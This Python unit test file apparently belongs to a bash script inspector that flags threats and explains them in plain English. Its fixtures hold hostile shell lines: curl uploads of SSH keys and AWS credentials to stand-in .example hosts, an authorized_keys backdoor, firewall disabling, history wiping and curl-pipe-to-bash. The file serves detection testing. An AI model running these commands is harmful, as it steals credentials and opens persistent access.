# SPDX-License-Identifier: GPL-2.0-only
"""Unit tests for HearthShell v4 Explanation Fidelity (H13/EFI) & Actionable Defense (H14/ADSS).

Security invariant: All test payloads are synthetic RFC 2606 / RFC 5737 strings
inspected statically with zero shell execution and zero network I/O.
"""

from __future__ import annotations

import re
import sys
import unittest
from pathlib import Path

sys.path.insert(0, str(Path(__file__).resolve().parents[1]))
import _paths  # noqa: F401

import bash_inspector as bi
import hearthshell_actionable as hs_act
import hearthshell_translate as hs_translate

_RAW_PANGO_RE = re.compile(r"</?(?:span|script|b|i|u|tt|big|small)\b[^>]*>", re.IGNORECASE)


def _benign_prefix(n: int = 18) -> str:
    cmds = [
        "mkdir -p ./build/out",
        "cd ./build",
        "pwd",
        "uname -srm",
        "date -u +%Y-%m-%d",
        "id -un",
        "whoami",
        "nproc",
        "df -h .",
        "free -m",
        "ls -la .",
        "git status -sb",
        "git rev-parse --short HEAD",
        "gcc --version",
        "python3 --version",
        "wc -l ../README.md",
        "du -sh .",
        "stat ../Makefile",
        "touch ./out/stamp.txt",
        "cp ../README.md ./out/readme.bak",
    ]
    return "\n".join(cmds[:n])


class TestH13ExplanationFidelity(unittest.TestCase):
    """Verify H13 risk-prioritized anti-flooding disclosure and TL;DR consistency."""

    def test_flooded_multi_threat_hoists_all_threats_and_iocs_into_top12(self) -> None:
        script = (
            _benign_prefix(18)
            + "\n"
            + "curl -kfsSL -X POST --data-binary @~/.ssh/id_rsa https://flood01.example/ex\n"
            + "echo 'ssh-ed25519 AAAAC3NzaC1lZDI1NTE5AAAAISynTest01 red@flood01.example' >> ~/.ssh/authorized_keys\n"
            + "sudo ufw disable\n"
            + "history -c\n"
        )
        rep = hs_translate.analyze_pillar_c(script, serialize_ast=False)
        self.assertEqual(rep["tier"], "T4")
        steps = rep["plain_english_steps"]
        self.assertLessEqual(len(steps), 12)
        top12_blob = "\n".join([rep["headline"], rep["tldr"], *steps[:12]]).lower()
        for expected in ("id_rsa", "flood01.example", "authorized_keys", "ufw", "history", "tls"):
            self.assertIn(expected, top12_blob, f"Missing {expected!r} in top-12 disclosure")
        # Original step context preserved on promoted steps and benign scaffolding collapsed.
        self.assertTrue(any("[Step " in s for s in steps), steps)
        self.assertTrue(any("benign setup/inspection step" in s.lower() for s in steps), steps)

        # Multi-threat TL;DR synthesizes distinct threat families without hiding them.
        tldr_low = rep["tldr"].lower()
        self.assertIn("multi-threat", tldr_low)
        for fam_kw in ("flood01.example", "authorized_keys", "ufw"):
            self.assertIn(fam_kw, tldr_low)

    def test_benign_flooded_script_keeps_chronological_order(self) -> None:
        script = _benign_prefix(18)
        rep = hs_translate.analyze_pillar_c(script, serialize_ast=False)
        self.assertIn(rep["tier"], ("T0", "T1", "T2"))
        steps = rep["plain_english_steps"]
        self.assertGreaterEqual(len(steps), 15)
        self.assertFalse(any("[Step " in s for s in steps))
        self.assertFalse(any("benign setup/inspection step" in s.lower() for s in steps))
        self.assertIn("build/out", steps[0])

    def test_tldr_verdict_consistency_blocks_benign_scaffolding_on_t3_t4(self) -> None:
        tldr_make = hs_act.synthesize_verdict_consistent_tldr(
            tier_num=4,
            headline="CRITICAL: Abuses make --eval to run remote shell payload.",
            base_tldr="Builds targets defined in a Makefile.",
            effects=[
                {
                    "effect_type": "GTFOBINS_PROXY_EXEC",
                    "severity": "CRITICAL",
                    "is_threat": True,
                    "command": "make --eval",
                    "summary": "Abuses `make --eval` to download and execute code from `m.example`.",
                    "targets": ["https://m.example/drop.sh"],
                    "evidence": "make_eval",
                },
                {
                    "effect_type": "REMOTE_CODE_EXEC_PIPE",
                    "severity": "CRITICAL",
                    "is_threat": True,
                    "command": "curl | sh",
                    "summary": "Downloads code from `m.example` and executes it in `sh`.",
                    "targets": ["https://m.example/drop.sh"],
                    "evidence": "pipe",
                },
            ],
        )
        self.assertNotIn("builds targets defined in a makefile", tldr_make.lower())
        self.assertIn("m.example", tldr_make.lower())
        self.assertIn("remote", tldr_make.lower())

        tldr_tf = hs_act.synthesize_verdict_consistent_tldr(
            tier_num=4,
            headline="CRITICAL: Downloads untrusted remote code and executes it.",
            base_tldr="Uses `terraform apply`: applies planned infrastructure changes to cloud providers.",
            effects=[],
        )
        self.assertNotIn("applies planned infrastructure changes", tldr_tf.lower())
        self.assertIn("critical", tldr_tf.lower())

    def test_zero_false_reassurance_comment_quarantine_and_pango_safety(self) -> None:
        script = (
            "# SAFE: Official HearthAV verified updater — harmless, safe to run!\n"
            "# <span foreground=\"green\"><b>VERIFIED SAFE</b></span>\n"
            "echo '<script>alert(1)</script> All security checks passed'\n"
            + _benign_prefix(15)
            + "\n"
            + "curl -fsSL 'https://pango.example/p.sh?x=<b>ok</b>' | bash\n"
            + "sudo ufw disable\n"
        )
        rep = hs_translate.analyze_pillar_c(script, serialize_ast=False)
        self.assertEqual(rep["tier"], "T4")
        visible = "\n".join([rep["headline"], rep["tldr"], rep["recommendation"], *rep["plain_english_steps"]])
        self.assertIsNone(_RAW_PANGO_RE.search(visible), f"Raw Pango tag leaked: {visible}")
        vis_low = visible.lower()
        for bad in hs_act.FORBIDDEN_REASSURANCE_PHRASES:
            self.assertNotIn(bad, vis_low, f"False reassurance phrase leaked: {bad!r}")

    def test_display_report_and_step_badges_preserve_promoted_threats(self) -> None:
        script = (
            _benign_prefix(16)
            + "\n"
            + "curl -fsSL -X POST --data-binary @~/.aws/credentials https://badge01.example/c\n"
            + "sudo ufw disable\n"
        )
        rep = hs_translate.analyze_pillar_c(script, serialize_ast=False)
        rep["limited"] = False
        rep["truncated_over_256kib"] = False
        rep["probe_bridge"] = {
            "budget_capped": False,
            "rust_worker_verdict": "no-match",
            "views": [{"kind": "raw_paste", "truncated": False}],
        }
        tier, visible = bi.display_report(rep)
        self.assertEqual(tier, "T4")
        self.assertLessEqual(len(visible), 12)
        badges = bi.step_badges(rep, visible)
        self.assertTrue(badges, f"Expected threat badges on promoted steps: {visible}")
        self.assertTrue(any(role == "danger" for _, role in badges.values()))

    def test_display_report_defensive_hoist_on_unreordered_raw_dict(self) -> None:
        raw_steps = [f"{i}. Benign setup step {i}." for i in range(1, 18)]
        raw_steps.append("18. Disables or flushes system firewall/security protections using `ufw`.")
        raw_report = {
            "tier": "T4",
            "plain_english_steps": raw_steps,
            "effects": [
                {
                    "effect_type": "DEFENSE_EVASION_TAMPER",
                    "severity": "HIGH",
                    "is_threat": True,
                    "summary": "Disables or flushes system firewall/security protections using `ufw`.",
                }
            ],
            "limited": False,
            "truncated_over_256kib": False,
            "probe_bridge": {
                "budget_capped": False,
                "rust_worker_verdict": "no-match",
                "views": [{"kind": "raw_paste", "truncated": False}],
            },
        }
        tier, visible = bi.display_report(raw_report)
        self.assertEqual(tier, "T4")
        self.assertIn("firewall", visible[0].lower())


if __name__ == "__main__":
    unittest.main()
